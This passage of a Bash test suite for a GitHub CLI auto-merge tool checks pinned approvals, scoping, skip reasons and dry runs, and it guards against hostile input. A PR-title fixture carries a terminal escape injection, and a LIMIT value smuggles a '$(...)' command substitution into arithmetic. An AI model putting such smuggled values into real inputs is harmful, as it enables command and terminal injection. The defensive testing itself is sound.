    source_view app/renovate 'Update foo/bar action to v2' "$(sha 3)" \
        "$(jq -nc --arg h "$(sha 3)" '[{author:{login:"bob"},state:"APPROVED",commit:{oid:$h}},{author:{login:"bob"},state:"CHANGES_REQUESTED",commit:{oid:$h}}]')" \
        >"$f/view-o_a-3.json"
    printf '%s\n' "${DIFF_A//checkout/bar}" >"$f/diff-o_a-3.diff"
    # o/a#4: bob approved an older commit; the bot pushed since.
    source_view app/renovate 'Update baz/qux action to v3' "$(sha 4)" \
        "$(jq -nc --arg h "$(sha 4 b)" '[{author:{login:"bob"},state:"APPROVED",commit:{oid:$h}}]')" \
        >"$f/view-o_a-4.json"
    printf '%s\n' "${DIFF_A//checkout/qux}" >"$f/diff-o_a-4.diff"
    # x/z#5: out of scope; never consulted.
    source_view app/renovate "$co" "$(sha 5)" "$ok_reviews" >"$f/view-x_z-5.json"
    printf '%s\n' "$DIFF_A" >"$f/diff-x_z-5.diff"

    # o/a open list: the source itself (same repo -> never its own proof).
    AUTO_FX_REPO=o/a
    jq -sc . <(pr_row 1 "$co" app/renovate false MERGEABLE "$(sha 1)" ci.yml) >"$f/list-o_a.json"

    AUTO_FX_REPO=o/b
    local n
    {
        pr_row 10 "$co" app/renovate false MERGEABLE "$(sha 10)" test.yml lint.yml
        pr_row 11 "$co" app/renovate false MERGEABLE "$(sha 11)" ci.yml
        pr_row 12 'Update actions/checkout action to v6' app/renovate false MERGEABLE "$(sha 12)" ci.yml
        pr_row 13 "$co" app/renovate true MERGEABLE "$(sha 13)" ci.yml
        pr_row 14 "$co" app/renovate false CONFLICTING "$(sha 14)" ci.yml
        pr_row 15 $'Update GitHub Actions (minor/patch)\033]0;pwned\007' app/renovate false MERGEABLE "$(sha 15)" ci.yml
        pr_row 16 "$co" app/renovate false MERGEABLE "$(sha 16)" ci.yml package-lock.json
        pr_row 17 "$co" alice false MERGEABLE "$(sha 17)" ci.yml
        pr_row 18 "$co" app/renovate false MERGEABLE "$(sha 18)" ci.yml
        pr_row 19 "$co" app/renovate false MERGEABLE "$(sha 19)" ci.yml
        pr_row 20 "$co" app/dependabot false MERGEABLE "$(sha 20)" ci.yml
        pr_row 21 "$co" app/renovate false MERGEABLE "$(sha 21)" ci.yml
        pr_row 22 'Update foo/bar action to v2' app/renovate false MERGEABLE "$(sha 22)" ci.yml
        pr_row 23 'Update baz/qux action to v3' app/renovate false MERGEABLE "$(sha 23)" ci.yml
        pr_row 24 "$co" app/renovate false MERGEABLE "not-a-sha" ci.yml
        pr_row 25 "$co" app/renovate false MERGEABLE "$(sha 25)" ci.yml
    } | jq -sc . >"$f/list-o_b.json"
    for n in 10 13 14 16 17 18 19 20 21 24; do
        printf '%s\n' "$DIFF_A2" >"$f/diff-o_b-$n.diff"
    done
    printf '%s\n' "$DIFF_B" >"$f/diff-o_b-11.diff"
    printf '%s\n' "${DIFF_A//v5/v6}" >"$f/diff-o_b-12.diff"
    printf '%s\n' "$DIFF_A" >"$f/diff-o_b-15.diff"
    printf '%s\n' "${DIFF_A//checkout/bar}" >"$f/diff-o_b-22.diff"
    printf '%s\n' "${DIFF_A//checkout/qux}" >"$f/diff-o_b-23.diff"
    # o/b#25 has no diff fixture: the fetch fails.
    printf 'CLEAN\n' >"$f/mss-o_b-10"
    printf 'BLOCKED\n' >"$f/mss-o_b-18"
    # o/b#19 has no mss fixture: status can't be determined.
    printf 'CLEAN\n' >"$f/mss-o_b-20"
    printf 'UNKNOWN\n' >"$f/mss-o_b-21"

    AUTO_FX_REPO=o/c
    jq -sc . <(pr_row 30 "$co" app/renovate false MERGEABLE "$(sha 30)" ci.yml) >"$f/list-o_c.json"
    printf '%s\n' "$DIFF_A" >"$f/diff-o_c-30.diff"
    printf 'CLEAN\n' >"$f/mss-o_c-30"

    printf '%s\n' o/a o/b >"$f/repos-o.txt"
}

drive_auto() {
    # drive_auto [VAR=val ...] -- run cmd_auto over the fixture scope.
    drive "" FX_DIR="$AUTO_FX" API_USER=bob AUTO_REPOS=o/0,o/a,o/b,o/c \
        ROLLUP_FILE="$FX/buckets-fail.json" GH_FAIL_MERGE_REPO=o/c "$@" -- cmd_auto
}

test_cmd_auto() {
    local ok=true
    make_auto_fixtures
    drive_auto

    assert_eq "a failure anywhere -> rc 1" "1" "$rc" || ok=false

    # The one clean match merges, pinned to the commit that was checked,
    # and the summary names the approval it relied on.
    assert_called "o/b#10 approval pinned to head" "^gh api -X POST repos/o/b/pulls/10/reviews -f event=APPROVE -f commit_id=$(sha 10) --silent\$" || ok=false
    assert_not_called "no unpinned approvals" '^gh pr review' || ok=false
    assert_called "o/b#10 merge pinned to head" "^gh pr merge 10 --repo o/b --squash --match-head-commit $(sha 10) --delete-branch\$" || ok=false
    assert_match "summary: merged count" 'Merged \(1\)' "$out" || ok=false
    assert_match "summary: merged links its approval" 'o/b#10 Update actions/checkout action to v5 \(approved in https://github.com/o/a/pull/1\)' "$out" || ok=false

    # Only o/b#10 and o/c#30 get approved or merged; nothing is ever closed.
    assert_not_called "nothing else approved" '/pulls/(1|1[1-9]|2[0-9])/reviews' || ok=false
    assert_not_called "nothing else merged" '^gh pr merge (1|1[1-9]|2[0-9]) ' || ok=false
    assert_not_called "nothing closed" '^gh pr close' || ok=false

    # Every skip reason, each left open.
    local pair num reason
    for pair in "o/a#1|no matching prior approval" \
                "o/b#11|no matching prior approval" \
                "o/b#12|no matching prior approval" \
                "o/b#13|draft" \
                "o/b#14|mergeable is CONFLICTING" \
                "o/b#15|title is not a single-dependency update" \
                "o/b#16|touches a lockfile, needs a human" \
                "o/b#18|checks failing" \
                "o/b#19|checks could not be determined" \
                "o/b#20|no matching prior approval" \
                "o/b#21|checks pending" \
                "o/b#22|no matching prior approval" \
                "o/b#23|no matching prior approval" \
                "o/b#24|head commit unknown" \
                "o/b#25|could not fetch the diff"; do
        num="${pair%%|*}"
        reason="${pair#*|}"
        assert_match "skip $num: $reason" "- ${num} .*: ${reason}\$" "$(strip_sgr_lines "$out")" || ok=false
    done
    assert_match "summary: skipped count" 'Skipped, left open \(15\)' "$out" || ok=false
    assert_not_called "human PR never looked at" '^gh pr diff 17 ' || ok=false

    # One repo failing to list, and one failing to merge, don't stop the rest.
    assert_match "failed: unlistable repo" 'o/0: could not list pull requests' "$out" || ok=false
    assert_match "failed: merge" 'o/c#30 Update actions/checkout action to v5: merge failed' "$out" || ok=false
    assert_match "summary: failed count" 'Failed, left open \(2\)' "$out" || ok=false
    assert_called "o/c#30 approve attempted" '^gh api -X POST repos/o/c/pulls/30/reviews ' || ok=false
    assert_not_match "no cap warnings under the limits" 'Warnings \(' "$out" || ok=false

    # The scope is the boundary: out-of-scope sources are never consulted.
    assert_not_called "x/z never read" 'x/z' || ok=false
    assert_called "search scoped to in-scope owners" '^gh search prs --owner o --reviewed-by @me --author app/renovate ' || ok=false
    # Each source is verified once, however many targets share its title.
    [[ "$(grep -c '^gh pr view 1 --repo o/a ' "$STUB_LOG_FILE")" == 1 ]] \
        || { echo "    source o/a#1 verified more than once"; ok=false; }

    record "cmd_auto() matching, skips, failures, summary" "$ok"
}

# The summary lines with the suite's SGR codes removed, one per line.
strip_sgr_lines() {
    printf '%s\n' "$1" | sed $'s/\033\\[[0-9;]*m//g'
}

test_cmd_auto_dry_run() {
    local ok=true
    drive_auto DRY_RUN=true GH_FAIL_MERGE_REPO=
    assert_eq "dry run, no failures -> rc 1 (o/0 still unlistable)" "1" "$rc" || ok=false
    assert_not_called "dry run approves nothing" '^gh (pr review|api -X POST)' || ok=false
    assert_not_called "dry run merges nothing" '^gh pr merge' || ok=false
    assert_match "dry run summary" 'Would merge \(2\)' "$out" || ok=false
    assert_match "dry run names the approval" 'o/c#30 .*\(approved in https://github.com/o/a/pull/1\)' "$out" || ok=false
    assert_match "dry run announced" 'Dry run' "$out" || ok=false

    # Clean run: rc 0.
    drive "" FX_DIR="$AUTO_FX" API_USER=bob AUTO_REPOS=o/a,o/c -- cmd_auto
    assert_eq "no failures -> rc 0" "0" "$rc" || ok=false
    assert_called "o/c#30 merged" "^gh pr merge 30 --repo o/c --squash --match-head-commit $(sha 30) --delete-branch\$" || ok=false

    # --owner expands to that owner's repos; a hostile title can't reach
    # the terminal through the summary.
    drive "" FX_DIR="$AUTO_FX" API_USER=bob AUTO_OWNER=o DRY_RUN=true -- cmd_auto
    assert_called "owner lookup" '^gh repo list o --no-archived ' || ok=false
    assert_match "owner scope reaches o/b" 'o/b#10' "$out" || ok=false
    assert_not_called "owner scope excludes o/c" 'o/c' || ok=false
    assert_no_control_bytes "summary inert" "$(strip_sgr "$out")" || ok=false

    record "cmd_auto() dry run and scope" "$ok"
}

test_cmd_auto_pins_and_caps() {
    local ok=true

    # A failed pinned approve is a failure, and nothing gets merged.
    drive "" FX_DIR="$AUTO_FX" API_USER=bob AUTO_REPOS=o/a,o/c GH_FAIL_REVIEW=1 -- cmd_auto
    assert_eq "approve failure -> rc 1" "1" "$rc" || ok=false
    assert_match "approve failure recorded" 'o/c#30 .*: approve failed' "$out" || ok=false
    assert_not_called "approve failure -> no merge" '^gh pr merge' || ok=false

    # approve_pr --head refuses rather than approve unpinned.
    drive "" REPO=o/r -- approve_pr --head not-a-sha 7 --repo o/r
    assert_eq "bad sha -> rc 1" "1" "$rc" || ok=false
    assert_no_calls "bad sha -> no approve" || ok=false
    drive "" -- approve_pr --head "$(sha 7)" 7
    assert_eq "unresolvable repo -> rc 1" "1" "$rc" || ok=false
    assert_not_called "unresolvable repo -> no approve" '/reviews' || ok=false

    # A full page of PRs, or a search at its cap, is called out: the PRs
    # and approvals past it were never looked at.
    drive "" FX_DIR="$AUTO_FX" API_USER=bob AUTO_REPOS=o/a,o/b LIMIT=16 AUTO_SEARCH_LIMIT=4 DRY_RUN=true -- cmd_auto
    assert_match "PR cap warned in summary" 'o/b: only the first 16 open PRs were checked; raise --limit' "$out" || ok=false
    assert_match "search cap warned in summary" 'approval search for app/renovate hit its 4-result cap' "$out" || ok=false
    assert_match "warnings counted" 'Warnings \(2\)' "$out" || ok=false
    assert_match "warnings shown live" 'only the first 16 open PRs' "$err" || ok=false
    assert_called "search asks for the cap" '--limit 4 ' || ok=false

    # LIMIT is held to a plain number before it reaches arithmetic.
    # shellcheck disable=SC2016  # the literal $(...) is the payload
    drive "" FX_DIR="$AUTO_FX" API_USER=bob AUTO_REPOS=o/a 'LIMIT=a[$(true)]' -- cmd_auto
    assert_match "non-numeric limit refused" '--limit must be a positive number' "$err" || ok=false
    assert_no_calls "non-numeric limit -> no gh calls" || ok=false

    record "cmd_auto() pinned approvals and cap warnings" "$ok"
}

test_cmd_auto_guards() {
    local ok=true
    drive "" API_USER=bob -- cmd_auto
    assert_eq "no scope -> rc 1" "1" "$rc" || ok=false
    assert_match "no scope reported" 'needs an explicit scope' "$err" || ok=false
    assert_no_calls "no scope -> no gh calls" || ok=false

    drive "" API_USER=bob AUTO_REPOS=o/a REPO=o/a -- cmd_auto
    assert_match "-R refused" 'takes --repos instead of -R' "$err" || ok=false

    drive "" API_USER=bob "AUTO_REPOS=o/a,o/b/c" -- cmd_auto
    assert_match "bad slug refused" 'Not an OWNER/REPO slug in --repos: o/b/c' "$err" || ok=false
    assert_no_calls "bad slug -> no gh calls" || ok=false

    drive "" API_USER=bob "AUTO_OWNER=o r" -- cmd_auto
    assert_match "bad owner refused" 'Not an owner name' "$err" || ok=false

    drive "" FX_DIR="$AUTO_FX" API_USER=bob AUTO_OWNER=nobody -- cmd_auto
    assert_match "failed owner lookup refused" 'Could not list repos for nobody' "$err" || ok=false

    drive "" FX_DIR="$AUTO_FX" AUTO_REPOS=o/a -- cmd_auto
    assert_match "unknown user refused" 'Could not determine the current GitHub user' "$err" || ok=false
    assert_not_called "unknown user -> no merges" '^gh pr (review|merge)' || ok=false

    record "cmd_auto() refuses without a sound scope" "$ok"
}

test_auto_main() {
    # The real script as its own process, where set -e is live (drive's
    # $(...) hides errexit): the whole fixture run must reach its summary,
    # and the flags must parse from anywhere on the command line.
    local ok=true
    drive "" FX_DIR="$AUTO_FX" API_USER=bob ROLLUP_FILE="$FX/buckets-fail.json" \
        GH_FAIL_MERGE_REPO=o/c -- "$BASH" "$AMP" --repos o/0,o/a,o/b,o/c auto --merge-strategy rebase
    assert_eq "errexit run -> rc 1 (failures)" "1" "$rc" || ok=false
    assert_match "errexit run reaches the summary" 'Failed, left open \(2\)' "$out" || ok=false
    assert_called "strategy and pin reach the merge" "^gh pr merge 10 --repo o/b --rebase --match-head-commit $(sha 10) --delete-branch\$" || ok=false

    drive "" FX_DIR="$AUTO_FX" API_USER=bob -- "$BASH" "$AMP" auto --dry-run --owner o
    assert_eq "errexit dry run -> rc 0" "0" "$rc" || ok=false
    assert_match "errexit dry run summary" 'Would merge \(1\)' "$out" || ok=false
    assert_not_called "errexit dry run merges nothing" '^gh pr (review|merge)' || ok=false

    local args
    for args in "list --dry-run" "review --owner o" "--repos o/a status 1" "--dry-run"; do
        # shellcheck disable=SC2086  # word-split the scenario's argv on purpose
        drive "" -- main $args
        assert_eq "[$args] -> rc 1" "1" "$rc" || ok=false
        assert_match "[$args] refused" 'only apply to the auto command' "$err" || ok=false
    done
    drive "" -- main auto --owner
    assert_match "--owner needs a value" 'Error: --owner requires a value' "$err" || ok=false

    record "gh amp auto as a process, and its flags" "$ok"
}

run_suite() {
    echo -e "${T_BLUE}Running gh-amp function tests...${T_NORMAL}"
    echo

    make_stub_dir
    # Single quotes: STUB_DIR is a global, expanded when the trap fires.
    trap 'rm -rf "$STUB_DIR"' EXIT

    test_sanitize
    test_valid_menu_choice
    test_resolve_owner_repo
    test_lookup_check_status
    test_classify_check_buckets
    test_refine_checks_status_fallback
    test_batch_pr_number_filter
    test_color_for_status
    test_draft_marker
    test_number_color
    test_display_inert
    test_log_streams
    test_sourceable
    test_pr_list_args
    test_checks_status
    test_batch_checks_status
    test_cmd_list
    test_cmd_status
    test_select_pr
    test_review_pr
    test_review_survives_failures
    test_cmd_review
    test_main
    test_bot_name
    test_parse_update_title
    test_normalize_diff
    test_update_key
    test_is_lockfile
    test_cmd_auto
    test_cmd_auto_dry_run
    test_cmd_auto_guards
    test_cmd_auto_pins_and_caps
    test_auto_main

    echo
    echo -e "Results: ${T_GREEN}$passed passed${T_NORMAL}, ${T_RED}$failed failed${T_NORMAL}"

    if (( failed > 0 )); then
        exit 1
    fi
}

run_suite "$@"
